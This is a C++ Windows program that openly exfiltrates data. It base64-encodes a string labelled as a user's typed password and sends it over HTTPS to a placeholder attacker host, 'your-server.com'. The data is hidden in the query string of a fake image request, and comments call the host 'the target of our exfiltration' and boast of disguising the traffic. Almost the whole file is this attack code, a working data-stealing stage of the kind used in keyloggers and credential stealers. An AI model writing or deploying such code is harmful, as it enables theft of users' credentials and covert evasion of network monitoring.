#include <iostream>
#include <windows.h>
#include <winhttp.h>
#include <string>
#include <vector>

// Function to encode data into base64
std::string base64_encode(const std::string& in) {
    std::string out;
    int val = 0, valb = -6;
    const std::string base64_chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    for (char c : in) {
        val = (val << 8) + static_cast<unsigned char>(c);
        valb += 8;
        while (valb >= 0) {
            out.push_back(base64_chars[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    if (valb > -6) {
        out.push_back(base64_chars[((val << 8) >> (valb + 8)) & 0x3F]);
    }
    while (out.size() % 4) {
        out.push_back('=');
    }
    return out;
}

int main() {
    // A secret whispered to its master
    std::string secret_data = "The user has typed: my-top-secret-password-123";
    std::string encoded_data = base64_encode(secret_data);

    HINTERNET hSession = WinHttpOpen(L"Kulx/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (hSession == NULL) {
        std::cerr << "Failed to open WinHTTP session." << std::endl;
        return 1;
    }

    // The target of our exfiltration
    HINTERNET hConnect = WinHttpConnect(hSession, L"your-server.com", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (hConnect == NULL) {
        std::cerr << "Failed to connect to the server." << std::endl;
        WinHttpCloseHandle(hSession);
        return 1;
    }

    // We make it look like a harmless image request
    std::wstring url = L"/images/profile.jpg?data=" + std::wstring(encoded_data.begin(), encoded_data.end());
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (hRequest == NULL) {
        std::cerr << "Failed to open request." << std::endl;
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return 1;
    }

    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        std::cerr << "Failed to send request." << std::endl;
    } else {
        std::cout << "The whisper has been sent." << std::endl;
    }

    // Cleanup handles, the ritual is complete
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return 0;
}
